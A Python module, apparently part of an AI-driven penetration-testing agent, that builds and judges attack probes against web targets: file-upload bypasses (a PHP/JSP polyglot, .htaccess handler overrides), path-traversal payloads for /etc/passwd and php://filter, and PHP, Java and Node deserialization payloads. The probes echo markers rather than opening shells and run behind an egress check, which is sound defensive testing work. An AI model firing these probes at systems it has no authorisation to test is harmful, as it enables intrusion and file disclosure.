"""P12-B 构造类检测工具：upload 解析绕过 / LFI·traversal / 反序列化 gadget。

设计约定（与 ``authz_tools.py`` / ``web_tools.py`` 一致）：

* **判定器是纯函数**：``judge_upload_probes`` / ``judge_traversal`` / ``judge_deserialize``
  不联网、不落盘、可离线单测；
* 网络只在 handler 里，统一走 ``app.security.egress.check_egress``，超时 12s，
  上传取回最多 3 跳重定向；
* 每个 handler 都返回 ``reason``——解释“为什么 confirmed/refuted”，禁止只给布尔；
* 无执行证明最高只能 ``candidate``：把“文件传上去了”说成 RCE 是假阳性来源；
* 无全局状态、不落盘、不 import ``app.agents.*``。

导出 ``CONSTRUCT_TOOL_SCHEMAS``（OpenAI function schema list）与 ``CONSTRUCT_HANDLERS``
（``dict[name, handler]``）；handler 签名
``async def h(args: dict, user_id: int = 0, task_id: str = "") -> dict``。
"""
from __future__ import annotations

import base64
import html
import json
import re
import secrets
from typing import Any
from urllib.parse import urlencode, urljoin, urlsplit, urlunsplit

import httpx

from app.security.egress import EgressBlocked, check_egress

TIMEOUT = 12.0
MAX_FETCH_BYTES = 64 * 1024
MAX_REDIRECTS = 3
MAX_BODY_SNIPPET = 200
USER_AGENT = "AIAS/1.0 (P12-B construct)"

# 可执行后缀：命中即“解析绕过”候选（是否真执行另说）
EXEC_EXTS = (
    ".php", ".php3", ".php4", ".php5", ".php7", ".phtml", ".pht",
    ".jsp", ".jspx", ".asp", ".aspx", ".ashx", ".cgi", ".pl", ".py",
)
# 静态回吐（源码回显）的判据：只收**源码特征**，不收 ``[EXEC:``。
# ``markup_for`` 的 php 分支执行后输出的就是 ``[EXEC:<marker>]``，把 ``[EXEC:``
# 当源码特征会让真执行永远判不出来（confirmed 不可达）。
RAW_ECHO_HINTS = ("<?php", "<?=", "<%", "GIF89a", "AddType", "application/x-httpd-php")
# 响应里的“反序列化入口指纹”
DESER_ERROR_SIGNATURES = (
    "ClassNotFoundException", "InvalidClassException", "StreamCorruptedException",
    "SerializationException", "java.io.ObjectInputStream", "unserialize()",
    "__PHP_Incomplete_Class", "Cannot deserialize", "deserialization",
    "Failed to deserialize", "Unexpected token", "ERR_INVALID_ARG_TYPE",
)
TRAVERSAL_SIGNATURES = (
    "root:x:0:0", "root:*:0:0", "[extensions]", "[fonts]", "flag{lfi_", "flag{deser_",
)
JAVA_MAGIC = b"\xac\xed\x00\x05"


# ---------------------------------------------------------------------------
# 网络层：egress + 超时 + 跳数上限
# ---------------------------------------------------------------------------


def _guard(url: str) -> str:
    raw = str(url or "").strip()
    if not raw:
        raise ValueError("empty url")
    candidate = raw if "://" in raw else "http://" + raw
    parsed = urlsplit(candidate)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise ValueError(f"url must be http(s): {raw}")
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    try:
        check_egress(parsed.hostname, port)
    except EgressBlocked as exc:
        raise PermissionError(str(exc)) from exc
    return candidate


def _with_variant(url: str, variant: Any) -> str:
    value = str(variant or "").strip()
    if not value:
        return url
    parts = urlsplit(url)
    query = parts.query + ("&" if parts.query else "") + urlencode({"variant": value})
    return urlunsplit((parts.scheme, parts.netloc, parts.path, query, parts.fragment))


def _headers(raw: Any) -> dict[str, str]:
    out: dict[str, str] = {}
    if isinstance(raw, dict):
        for key, value in raw.items():
            if key is None or value is None:
                continue
            out[str(key)] = str(value)
    if "user-agent" not in {k.lower() for k in out}:
        out["User-Agent"] = USER_AGENT
    return out


def _snippet(text: str, limit: int = MAX_BODY_SNIPPET) -> str:
    body = str(text or "")
    return body if len(body) <= limit else body[:limit] + "…"


def _body_text_ex(resp: httpx.Response) -> tuple[str, bool]:
    """返回 (截断后的文本, 是否被 64KB 窗口截断)。

    截断标志必须往上传，否则判定器无法区分“没有执行标记”和
    “标记落在抓取窗口外”，会把真执行静默降级成 candidate 且不给理由。
    """
    try:
        content = resp.content
    except Exception:  # noqa: BLE001  取 body 失败不该让判定崩掉
        return "", False
    raw = content[:MAX_FETCH_BYTES]
    return raw.decode("utf-8", errors="replace"), len(content) > MAX_FETCH_BYTES


def _body_text(resp: httpx.Response) -> str:
    return _body_text_ex(resp)[0]


def _json_of(resp: httpx.Response) -> dict:
    try:
        obj = resp.json()
    except (ValueError, UnicodeDecodeError):
        return {}
    return obj if isinstance(obj, dict) else {}


def _find_stored(obj: Any, depth: int = 0) -> str:
    """从响应 JSON 里挖出“落盘路径/可取回 URL”。"""
    if depth > 4:
        return ""
    if isinstance(obj, dict):
        for key in ("stored", "stored_path", "path", "url", "location", "file", "filename"):
            value = obj.get(key)
            if isinstance(value, str) and value.strip():
                return value.strip()
        for value in obj.values():
            found = _find_stored(value, depth + 1)
            if found:
                return found
    elif isinstance(obj, list):
        for value in obj[:10]:
            found = _find_stored(value, depth + 1)
            if found:
                return found
    return ""


# ---------------------------------------------------------------------------
# upload：探针构造 + 判定
# ---------------------------------------------------------------------------

UPLOAD_PROBE_IDS = (
    "U1_plain", "U2_dual_ext", "U3_upper", "U4_trailing_dot", "U4_trailing_space",
    "U5_ctype_spoof", "U6_polyglot", "U7_htaccess",
)


def markup_for(marker: str) -> str:
    """多语言 payload：php / jsp / asp 同时可解析，`[EXEC:<marker>]` 是执行证明。"""
    return (
        "GIF89a;\n"
        f"<?php /* [EXEC:{marker}] */ echo '[EXEC:{marker}]'; ?>\n"
        f"<%-- [EXEC:{marker}] --%>\n"
        f"<%@ page import=\"java.lang.*\" %>[EXEC:{marker}]\n"
        f"<!-- [EXEC:{marker}] -->\n"
    )


def build_upload_probes(filename: str, marker: str) -> list[dict[str, Any]]:
    """固定的 8 条探针（顺序稳定，便于复现与对照）。"""
    base = (filename or "aias_probe").strip() or "aias_probe"
    body = markup_for(marker).encode("utf-8")
    htaccess = (
        b"AddType application/x-httpd-php .jpg\n"
        b"AddHandler application/x-httpd-php .gif\n"
        + f"# [EXEC:{marker}]\n".encode("utf-8")
    )
    return [
        {"id": "U1_plain", "filename": f"{base}.php",
         "content": body, "content_type": "application/x-php"},
        {"id": "U2_dual_ext", "filename": f"{base}.php.jpg",
         "content": body, "content_type": "image/jpeg"},
        {"id": "U3_upper", "filename": f"{base}.pHp",
         "content": body, "content_type": "application/octet-stream"},
        {"id": "U4_trailing_dot", "filename": f"{base}.php.",
         "content": body, "content_type": "image/jpeg"},
        {"id": "U4_trailing_space", "filename": f"{base}.php ",
         "content": body, "content_type": "image/jpeg"},
        {"id": "U5_ctype_spoof", "filename": f"{base}.php",
         "content": body, "content_type": "image/png"},
        {"id": "U6_polyglot", "filename": f"{base}.gif",
         "content": body, "content_type": "image/gif"},
        {"id": "U7_htaccess", "filename": ".htaccess",
         "content": htaccess, "content_type": "text/plain"},
    ]


def _looks_executable(name: str) -> bool:
    """可执行后缀判定：末段是执行后缀，或**双扩展名**里含执行段（shell.php.jpg）。"""
    low = (name or "").strip().lower()
    while low and low[-1] in (" ", "."):
        low = low[:-1]
    if low.endswith(EXEC_EXTS):
        return True
    parts = low.split(".")
    return any(f".{part}" in EXEC_EXTS for part in parts[1:-1])


def _looks_like_raw_payload(body: str, raw_hints: tuple[str, ...]) -> bool:
    """回显是不是“把上传文件原样吐回来”（静态服务）——这不等于执行。

    判据只用**源码特征**（``<?php`` / ``GIF89a`` / ``<%`` / ``AddType``），
    **不含** ``[EXEC:``：``markup_for`` 里 php 的执行回显就是 ``[EXEC:<marker>]``，
    一旦把 ``[EXEC:`` 当源码特征，真执行会被自己的执行证明反证成“原样回吐”，
    形成“confirmed 永远不可达”的死锁。源码回显由 ``<?php``/``GIF89a`` 兜住。

    先做 HTML 实体还原再比对：``&lt;?php`` 这种转义回吐也是源码回显，
    不能因为服务端转义就漏掉。
    """
    text = html.unescape(str(body or ""))
    return any(hint and hint in text for hint in raw_hints)


# 源码展示区：<pre>/<code>/<textarea> 里贴源码很常见，遮掉后不影响别处的执行痕迹
SOURCE_BLOCK_RE = re.compile(
    r"<(pre|code|textarea|samp|xmp)\b[^>]*>(.*?)</\1\s*>", re.IGNORECASE | re.DOTALL)


def _strip_source_regions(body: str, raw_hints: tuple[str, ...]) -> tuple[str, bool]:
    """把“含源码特征的源码展示区”整块遮蔽，返回 (新文本, 是否遮过)。

    只遮**区块内部本身带源码特征**的区块：执行输出被包在 ``<pre>`` 里的页面
    （容器输出常见）不会被误遮，源码副本被包在 ``<pre>`` 里的页面才遮。
    """
    masked = False

    def repl(match: re.Match[str]) -> str:
        nonlocal masked
        if _looks_like_raw_payload(match.group(2), raw_hints):
            masked = True
            return " "
        return match.group(0)

    return SOURCE_BLOCK_RE.sub(repl, body), masked


def _body_view(body: str, raw_hints: tuple[str, ...]) -> tuple[str, bool]:
    """判定视角的 body：HTML 实体还原 + 源码展示区遮蔽。返回 (文本, 是否遮过)。

    marker 与 raw_hints 必须用**同一份文本**判定：如果 marker 看原文、
    源码特征看遮蔽后的文本，就是“两边各取一次有利结果”，会造出假 confirmed。
    """
    text = html.unescape(str(body or ""))
    return _strip_source_regions(text, raw_hints)


def _fetch_blocks_proof(fetch_status: Any) -> bool:
    """取回状态本身是失败（4xx/5xx）时，响应体不能当执行证明。

    错误页回显 payload / 回显 marker 都不是“解析执行”。取不到状态（0/None）
    视为未知，不在这里拦——纯函数判定器要能被离线单测直接喂 probes。
    """
    try:
        status = int(fetch_status or 0)
    except (TypeError, ValueError):
        return False
    return status >= 400


def judge_upload_probes(probes: list[dict[str, Any]], marker: str,
                        raw_hints: tuple[str, ...] = RAW_ECHO_HINTS) -> dict[str, Any]:
    """upload 判定（纯函数）。

    confirmed ：取回内容出现 marker **且** 不是原样回吐（真解析执行的回显里没有源码特征）
    candidate ：被接受且保留可执行后缀（含双扩展名），但拿不到执行证明
    refuted   ：全部被拒 / 全部重命名 / 全部强制下载

    三条“拿不到证明就不算 confirmed”的边界（比旧版更严，不是放宽）：
    * ``body_truncated``：取回被 64KB 窗口截断，无法证明页面里没有源码副本；
    * 取回状态 4xx/5xx：错误页回显不构成执行证明；
    * 源码展示区（``<pre>`` 等）里的源码副本被遮蔽后，若页面别处仍有 marker
      且页面本身没有源码特征，则算执行（旧版会因为“页面里同时有源码副本”漏判）。
    """
    accepted = [p for p in probes if p.get("accepted")]
    executed: list[dict[str, Any]] = []
    stored_only: list[dict[str, Any]] = []
    truncated: list[dict[str, Any]] = []
    status_blocked: list[dict[str, Any]] = []
    source_masked: list[str] = []
    for probe in accepted:
        body = str(probe.get("fetch_body") or "")
        view, masked = _body_view(body, raw_hints)
        if masked:
            source_masked.append(str(probe.get("id")))
        has_marker = bool(marker) and marker in view
        is_raw = _looks_like_raw_payload(view, raw_hints)
        cut = bool(probe.get("body_truncated"))
        if cut:
            truncated.append(probe)
        if _fetch_blocks_proof(probe.get("fetch_status")):
            status_blocked.append(probe)
            continue
        if not has_marker:
            continue
        if cut or is_raw:
            stored_only.append(probe)
            continue
        executed.append(probe)
    exec_like = [p for p in accepted if _looks_executable(str(p.get("stored_name") or p.get("filename") or ""))]
    rejected = [p for p in probes if not p.get("accepted")]
    detail = {
        "probes": len(probes),
        "accepted": [p.get("id") for p in accepted],
        "rejected": [p.get("id") for p in rejected],
        "statuses": {str(p.get("id")): p.get("status") for p in probes},
    }
    if executed:
        hit = executed[0]
        masked_note = ("；页面里另有源码副本（已遮蔽源码展示区）" if hit.get("id") in source_masked else "")
        return {
            "verdict": "confirmed",
            "reason": (
                f"上传的 {hit.get('id')} 被服务端解析执行：取回 {hit.get('fetch_url')} "
                f"时回显执行标记 {marker}（说明文件落在可执行目录且解析器认了这个后缀）{masked_note}"
            ),
            "evidence": {"id": hit.get("id"), "stored": hit.get("stored"),
                         "fetch_status": hit.get("fetch_status"),
                         "source_masked": hit.get("id") in source_masked,
                         "snippet": _snippet(hit.get("fetch_body") or "")},
            **detail,
        }
    if exec_like:
        hit = exec_like[0]
        notes = []
        if stored_only:
            notes.append("；取回内容是原样回吐（静态服务）或执行标记被截断，不算执行")
        if truncated:
            notes.append(f"；body_truncated=true（{'/'.join(str(p.get('id')) for p in truncated)} "
                         f"的取回被截断在 {MAX_FETCH_BYTES} 字节，标记可能落在窗口外，"
                         "未找到执行标记不代表未执行）")
        if status_blocked:
            notes.append(f"；取回状态 {status_blocked[0].get('fetch_status')}（"
                         f"{'/'.join(str(p.get('id')) for p in status_blocked)}）："
                         "错误页回显不构成执行证明")
        return {
            "verdict": "candidate",
            "reason": (
                f"{hit.get('id')} 被接受且文件名保留可执行后缀 {hit.get('stored_name')}，"
                f"但取回未出现执行证明：解析绕过成立，是否 RCE 取决于 Web 容器配置"
                + "".join(notes)
            ),
            "evidence": {"id": hit.get("id"), "stored": hit.get("stored"),
                         "fetch_status": hit.get("fetch_status"),
                         "raw_echo": [p.get("id") for p in stored_only],
                         "body_truncated": [p.get("id") for p in truncated],
                         "fetch_status_blocked": [p.get("id") for p in status_blocked],
                         "source_masked": source_masked,
                         "snippet": _snippet(hit.get("fetch_body") or "")},
            **detail,
        }
    return {
        "verdict": "refuted",
        "reason": (
            f"{len(probes)} 条探针中 {len(accepted)} 条被接受但没有一条保留可执行后缀"
            "（重命名/强转下载/白名单校验都可能），未发现解析绕过"
        ),
        "evidence": {"accepted": detail["accepted"], "statuses": detail["statuses"],
                     "body_truncated": [p.get("id") for p in truncated]},
        **detail,
    }


async def upload_bypass_probe(args: dict, user_id: int = 0, task_id: str = "") -> dict:
    url = _with_variant(_guard(args.get("url")), args.get("variant"))
    field = str(args.get("field") or "file")
    marker = str(args.get("marker") or f"AIASEXEC{secrets.token_hex(6)}")
    headers = _headers(args.get("headers"))
    filename_hint = str(args.get("filename") or "aias_probe")
    probe_url = str(args.get("probe_url") or "")
    base = f"{urlsplit(url).scheme}://{urlsplit(url).netloc}/"
    probes: list[dict[str, Any]] = []

    async with httpx.AsyncClient(timeout=TIMEOUT, trust_env=False,
                                 follow_redirects=False) as client:
        for probe in build_upload_probes(filename_hint, marker):
            record: dict[str, Any] = {
                "id": probe["id"], "filename": probe["filename"], "status": 0,
                "accepted": False, "stored": "", "stored_name": probe["filename"],
                "fetch_url": "", "fetch_status": 0, "fetch_body": "",
                "body_truncated": False, "error": "",
            }
            try:
                resp = await client.post(
                    url, headers=headers,
                    files={field: (probe["filename"], probe["content"], probe["content_type"])},
                )
                record["status"] = resp.status_code
                record["accepted"] = 200 <= resp.status_code < 300
                record["body_snippet"] = _snippet(_body_text(resp))
                stored = _find_stored(_json_of(resp))
                if stored:
                    record["stored"] = stored
                    record["stored_name"] = stored.rstrip("/").split("/")[-1] or stored
            except (httpx.HTTPError, ValueError, PermissionError) as exc:
                record["error"] = f"{type(exc).__name__}: {exc}"
                probes.append(record)
                continue

            if not record["accepted"] or not record["stored"]:
                probes.append(record)
                continue

            fetch_url = probe_url.replace("{name}", record["stored"].rstrip("/").split("/")[-1]) \
                if probe_url else (
                    record["stored"] if record["stored"].startswith("http")
                    else urljoin(base, record["stored"].lstrip("/"))
                )
            record["fetch_url"] = fetch_url
            try:
                fetched = await client.get(fetch_url, headers=headers)
                record["fetch_status"] = fetched.status_code
                fetch_text, truncated = _body_text_ex(fetched)
                record["fetch_body"] = fetch_text
                record["body_truncated"] = truncated
            except (httpx.HTTPError, ValueError, PermissionError) as exc:
                record["error"] = f"fetch failed: {type(exc).__name__}: {exc}"
            probes.append(record)

    verdict = judge_upload_probes(probes, marker)
    return {
        "ok": True,
        "tool": "upload_bypass_probe",
        "url": url,
        "marker": marker,
        "verdict": verdict["verdict"],
        "reason": verdict["reason"],
        "evidence": verdict["evidence"],
        "accepted": verdict.get("accepted"),
        "rejected": verdict.get("rejected"),
        "probes": [{k: p.get(k) for k in
                    ("id", "filename", "status", "accepted", "stored", "fetch_status", "error")}
                   for p in probes],
    }


# ---------------------------------------------------------------------------
# LFI / traversal：payload 构造 + 判定
# ---------------------------------------------------------------------------


def build_traversal_payloads(depth: int = 6, target: str = "/etc/passwd") -> list[dict[str, str]]:
    """固定 8 条 payload（编码层级 / 折半过滤 / 绝对路径 / 包装器 / 空字节）。"""
    depth = max(1, min(int(depth or 6), 12))
    name = target.lstrip("/")
    up = "../" * depth
    up_flat = "....//" * depth
    once = "%2e%2e%2f" * depth
    twice = "%252e%252e%252f" * depth
    return [
        {"id": "L1_dotdot", "payload": f"{up}{name}"},
        {"id": "L2_half_filter", "payload": f"{up_flat}{name}"},
        {"id": "L3_urlencode", "payload": f"{once}{name}"},
        {"id": "L4_double_encode", "payload": f"{twice}{name}"},
        {"id": "L5_absolute", "payload": f"/{name}"},
        {"id": "L6_php_filter",
         "payload": "php://filter/convert.base64-encode/resource=index.php"},
        {"id": "L7_windows", "payload": ("..\\" * depth) + "windows\\win.ini"},
        {"id": "L8_nullbyte", "payload": f"/{name}%00.png"},
    ]


def judge_traversal(probes: list[dict[str, Any]], *, baseline_len: int = 0,
                    baseline_status: int = 200,
                    signatures: tuple[str, ...] = TRAVERSAL_SIGNATURES) -> dict[str, Any]:
    """LFI 判定（纯函数）。

    confirmed ：任一条 payload 的响应出现 signature
    candidate ：有状态码异常（5xx / 与基线不同）或同 200 下长度明显不同，但无 signature
    refuted   ：全部 4xx 或与基线完全一致
    """
    hits = []
    for probe in probes:
        body = str(probe.get("body") or "")
        matched = [sig for sig in signatures if sig and sig in body]
        if matched:
            hits.append({**probe, "signature": matched[0]})
    if not hits:
        # php://filter 的返回是 base64，单独解一次
        for probe in probes:
            body = str(probe.get("body") or "")
            decoded = _try_b64(body)
            if decoded and ("<?php" in decoded or "root:x:0:0" in decoded):
                hits.append({**probe, "signature": "base64(<?php)"})
                break
    if hits:
        hit = hits[0]
        return {
            "verdict": "confirmed",
            "reason": (
                f"{hit.get('id')} 命中路径遍历：响应里出现 {hit['signature']!r}"
                f"（payload={hit.get('payload')}），说明服务端未规范化路径"
            ),
            "evidence": {"id": hit.get("id"), "payload": hit.get("payload"),
                         "status": hit.get("status"), "snippet": _snippet(hit.get("body") or "")},
            "hits": [{"id": h.get("id"), "signature": h.get("signature")} for h in hits],
        }
    anomalies = []
    for probe in probes:
        status = int(probe.get("status") or 0)
        body_len = len(str(probe.get("body") or ""))
        if status and status not in (200, 204, 301, 302, 400, 401, 403, 404):
            anomalies.append(probe)          # 5xx：后端确实被异常输入影响
        elif (status == 200 and baseline_status == 200 and baseline_len
              and abs(body_len - baseline_len) > baseline_len * 0.2):
            anomalies.append(probe)          # 同样 200 但内容长度明显不同
    if anomalies:
        return {
            "verdict": "candidate",
            "reason": (
                f"{len(anomalies)} 条 payload 的响应与基线不同（状态/长度），但没有命中 signature；"
                "需要 OOB 或盲测确认是否真的读到了文件"
            ),
            "evidence": {"anomalies": [p.get("id") for p in anomalies],
                         "statuses": {str(p.get("id")): p.get("status") for p in probes}},
            "hits": [],
        }
    return {
        "verdict": "refuted",
        "reason": (
            f"{len(probes)} 条 payload 全部被拒或返回同一份内容（无 signature），"
            "未发现目录遍历/任意文件读取"
        ),
        "evidence": {"statuses": {str(p.get("id")): p.get("status") for p in probes}},
        "hits": [],
    }


def _try_b64(text: str) -> str:
    compact = "".join(str(text or "").split())
    if len(compact) < 24:
        return ""
    try:
        return base64.b64decode(compact, validate=True).decode("utf-8", errors="replace")
    except (ValueError, base64.binascii.Error):
        return ""


async def lfi_traversal_probe(args: dict, user_id: int = 0, task_id: str = "") -> dict:
    url = _with_variant(_guard(args.get("url")), args.get("variant"))
    param = str(args.get("param") or "file")
    depth = int(args.get("depth") or 6)
    target = str(args.get("target") or "/etc/passwd")
    signatures = args.get("signatures")
    sigs = tuple(signatures) if isinstance(signatures, list) and signatures else TRAVERSAL_SIGNATURES
    headers = _headers(args.get("headers"))
    raw_template = str(args.get("raw") or "")

    async def fetch(client: httpx.AsyncClient, probe: dict) -> dict[str, Any]:
        payload = probe["payload"]
        if raw_template:
            request_url = raw_template.replace("{payload}", payload).replace(
                "{payload_urlencode}", urlencode({"x": payload})[2:])
        else:
            joiner = "&" if urlsplit(url).query else "?"
            request_url = f"{url}{joiner}{param}={payload}"
        record = {"id": probe["id"], "payload": payload, "url": request_url,
                  "status": 0, "body": "", "error": ""}
        try:
            resp = await client.get(request_url, headers=headers)
            record["status"] = resp.status_code
            record["body"] = _body_text(resp)
        except (httpx.HTTPError, ValueError, PermissionError) as exc:
            record["error"] = f"{type(exc).__name__}: {exc}"
        return record

    async with httpx.AsyncClient(timeout=TIMEOUT, trust_env=False,
                                 follow_redirects=False) as client:
        baseline = await fetch(client, {"id": "L0_baseline", "payload": "index.html"})
        probes = []
        for probe in build_traversal_payloads(depth, target):
            probes.append(await fetch(client, probe))

    verdict = judge_traversal(probes, baseline_len=len(str(baseline.get("body") or "")),
                              baseline_status=int(baseline.get("status") or 0),
                              signatures=sigs)
    return {
        "ok": True,
        "tool": "lfi_traversal_probe",
        "url": url,
        "param": param,
        "verdict": verdict["verdict"],
        "reason": verdict["reason"],
        "evidence": verdict["evidence"],
        "hits": verdict.get("hits", []),
        "probes": [{k: p.get(k) for k in ("id", "payload", "status", "error")} for p in probes],
    }


# ---------------------------------------------------------------------------
# 反序列化：payload 构造 + 判定
# ---------------------------------------------------------------------------


def build_deser_payloads(kind: str, marker: str, oob_url: str = "") -> list[dict[str, Any]]:
    """按 kind 生成载荷；auto = 三族全发。"""
    kind = (kind or "auto").strip().lower()
    php = (f'O:8:"LabShell":1:{{s:3:"cmd";s:{len(marker)}:"{marker}";}}')
    if oob_url:
        php = (f'O:9:"LabOobRce":1:{{s:3:"url";s:{len(oob_url)}:"{oob_url}";}}')
    java_tail = b"\x00\x00\x00\x01" + marker.encode("utf-8")[:24]
    node = json.dumps({"rce": f"_$$ND_FUNC$$_function(){{return '{marker}'}}()"})
    items = {
        "php": [{"id": "D_php_pop", "kind": "php", "payload": php,
                 "content_type": "application/x-www-form-urlencoded"}],
        "java": [{"id": "D_java_readobject",
                  "kind": "java",
                  "payload": base64.b64encode(JAVA_MAGIC + java_tail).decode(),
                  "content_type": "application/x-java-serialized-object"}],
        "node": [{"id": "D_node_proto", "kind": "node", "payload": node,
                  "content_type": "application/json"}],
    }
    if kind == "auto":
        return items["php"] + items["java"] + items["node"]
    return items.get(kind, [])


def judge_deserialize(probes: list[dict[str, Any]], marker: str) -> dict[str, Any]:
    """反序列化判定（纯函数）。

    confirmed ：回显 marker（POP/原型链被触发）或 java 入口出现 readObject 异常指纹
    candidate ：状态码异常但无指纹（可能需要 OOB）
    refuted   ：全部被拒或与基线一致
    """
    executed, entry, anomalies = [], [], []
    for probe in probes:
        body = str(probe.get("body") or "")
        status = int(probe.get("status") or 0)
        if marker and marker in body:
            executed.append(probe)
            continue
        matched = [sig for sig in DESER_ERROR_SIGNATURES if sig in body]
        if probe.get("kind") == "java" and matched:
            entry.append({**probe, "signature": matched[0]})
            continue
        if probe.get("kind") != "java" and matched:
            anomalies.append(probe)
            continue
        if status and status not in (200, 201, 400, 401, 403, 404, 415, 406):
            anomalies.append(probe)

    if executed:
        hit = executed[0]
        return {
            "verdict": "confirmed",
            "reason": (
                f"{hit.get('id')}（{hit.get('kind')}）回显执行标记 {marker}："
                "服务端把不可信输入交给了反序列化/求值路径并执行了其中的逻辑"
            ),
            "evidence": {"id": hit.get("id"), "kind": hit.get("kind"),
                         "status": hit.get("status"), "snippet": _snippet(hit.get("body") or "")},
        }
    if entry:
        hit = entry[0]
        return {
            "verdict": "confirmed",
            "reason": (
                f"{hit.get('id')} 返回 readObject 层异常 {hit.get('signature')}"
                "（说明字节真的进了 ObjectInputStream）；Java 反序列化入口确认，差一条可用 gadget 链"
            ),
            "evidence": {"id": hit.get("id"), "status": hit.get("status"),
                         "signature": hit.get("signature"),
                         "snippet": _snippet(hit.get("body") or "")},
        }
    if anomalies:
        return {
            "verdict": "candidate",
            "reason": (
                f"{len(anomalies)} 条载荷触发异常响应（{anomalies[0].get('status')}）但无执行/异常指纹；"
                "盲反序列化需要 OOB 回连确认"
            ),
            "evidence": {"ids": [p.get("id") for p in anomalies]},
        }
    return {
        "verdict": "refuted",
        "reason": (
            f"{len(probes)} 条载荷均被拒或与基线一致，未出现执行标记与反序列化异常指纹"
        ),
        "evidence": {"statuses": {str(p.get("id")): p.get("status") for p in probes}},
    }


async def deserialize_probe(args: dict, user_id: int = 0, task_id: str = "") -> dict:
    url = _with_variant(_guard(args.get("url")), args.get("variant"))
    marker = str(args.get("marker") or f"AIASDESER{secrets.token_hex(6)}")
    oob_url = str(args.get("oob_url") or "")
    body_key = str(args.get("body_key") or "data")
    headers = _headers(args.get("headers"))
    payloads = build_deser_payloads(str(args.get("kind") or "auto"), marker, oob_url)
    if not payloads:
        return {"ok": False, "error": "unknown kind", "reason": "kind must be auto|java|php|node"}

    probes: list[dict[str, Any]] = []
    async with httpx.AsyncClient(timeout=TIMEOUT, trust_env=False,
                                 follow_redirects=False) as client:
        for item in payloads:
            record = {"id": item["id"], "kind": item["kind"], "status": 0, "body": "", "error": ""}
            try:
                if item["kind"] == "php":
                    resp = await client.post(url, headers=headers,
                                             data={body_key: item["payload"]})
                else:
                    resp = await client.post(
                        url,
                        headers={**headers, "Content-Type": item["content_type"]},
                        content=item["payload"].encode("utf-8"))
                record["status"] = resp.status_code
                record["body"] = _body_text(resp)
            except (httpx.HTTPError, ValueError, PermissionError) as exc:
                record["error"] = f"{type(exc).__name__}: {exc}"
            probes.append(record)

    verdict = judge_deserialize(probes, marker)
    payload = {
        "ok": True,
        "tool": "deserialize_probe",
        "url": url,
        "marker": marker,
        "verdict": verdict["verdict"],
        "reason": verdict["reason"],
        "evidence": verdict["evidence"],
        "probes": [{k: p.get(k) for k in ("id", "kind", "status", "error")} for p in probes],
    }
    if oob_url:
        payload["oob_required"] = True
        payload["oob_url"] = oob_url
        if verdict["verdict"] == "confirmed":
            payload["reason"] = (
                "载荷里带 OOB 回连；本地虽有响应指纹，但盲反序列化必须以 oob_poll 拿到 callback 为准"
            )
            payload["verdict"] = "candidate"
    return payload


# ---------------------------------------------------------------------------
# 导出
# ---------------------------------------------------------------------------

CONSTRUCT_TOOL_SCHEMAS = [
    {"type": "function", "function": {
        "name": "upload_bypass_probe",
        "description": (
            "Probe upload parsing bypass with 8 fixed probes (plain .php, dual extension, "
            "case, trailing dot/space, Content-Type spoof, GIF89a polyglot, .htaccess). "
            "Fetches the stored file back and only reports confirmed when the execution "
            "marker is echoed; otherwise candidate/refuted. Always returns a reason."
        ),
        "parameters": {"type": "object", "properties": {
            "url": {"type": "string", "description": "Upload endpoint (POST multipart/form-data)"},
            "field": {"type": "string", "description": "File field name, default file"},
            "filename": {"type": "string", "description": "Probe base filename"},
            "marker": {"type": "string", "description": "Execution marker, random by default"},
            "headers": {"type": "object", "additionalProperties": {"type": "string"},
                        "description": "Extra headers (Cookie/Authorization)"},
            "variant": {"type": "string", "enum": ["a", "b"],
                        "description": "Lab variant appended as ?variant="},
            "probe_url": {"type": "string",
                          "description": "Fetch-back URL template, {name} = stored basename"},
        }, "required": ["url"]}}},
    {"type": "function", "function": {
        "name": "lfi_traversal_probe",
        "description": (
            "Probe local file inclusion / path traversal with 8 fixed payloads (dot-dot, "
            "half filter, single/double URL encoding, absolute path, php://filter, Windows "
            "backslash, null byte). Confirmed only when a signature (root:x:0:0, [extensions], "
            "flag{lfi_) appears in the response. Always returns a reason."
        ),
        "parameters": {"type": "object", "properties": {
            "url": {"type": "string", "description": "Endpoint that takes the file parameter"},
            "param": {"type": "string", "description": "Parameter name, default file"},
            "depth": {"type": "number", "description": "Number of ../ segments, default 6"},
            "target": {"type": "string", "description": "Target file, default /etc/passwd"},
            "signatures": {"type": "array", "items": {"type": "string"},
                           "description": "Override success signatures"},
            "headers": {"type": "object", "additionalProperties": {"type": "string"}},
            "variant": {"type": "string", "enum": ["a", "b"]},
            "raw": {"type": "string",
                    "description": "Raw URL template with {payload} placeholder"},
        }, "required": ["url"]}}},
    {"type": "function", "function": {
        "name": "deserialize_probe",
        "description": (
            "Probe insecure deserialization with Java (readObject exception fingerprint), "
            "PHP (POP chain marker echo) and Node (prototype/function payload) probes. "
            "confirmed needs the execution marker echo or a readObject-layer exception; "
            "blind cases require oob_url + oob_poll. Always returns a reason."
        ),
        "parameters": {"type": "object", "properties": {
            "url": {"type": "string", "description": "Deserialization sink endpoint"},
            "kind": {"type": "string", "enum": ["auto", "java", "php", "node"]},
            "marker": {"type": "string", "description": "Execution marker, random by default"},
            "headers": {"type": "object", "additionalProperties": {"type": "string"}},
            "variant": {"type": "string", "enum": ["a", "b"]},
            "body_key": {"type": "string", "description": "Form field carrying the payload"},
            "oob_url": {"type": "string", "description": "OOB callback URL (P6) for blind cases"},
        }, "required": ["url"]}}},
]

CONSTRUCT_HANDLERS = {
    "upload_bypass_probe": upload_bypass_probe,
    "lfi_traversal_probe": lfi_traversal_probe,
    "deserialize_probe": deserialize_probe,
}
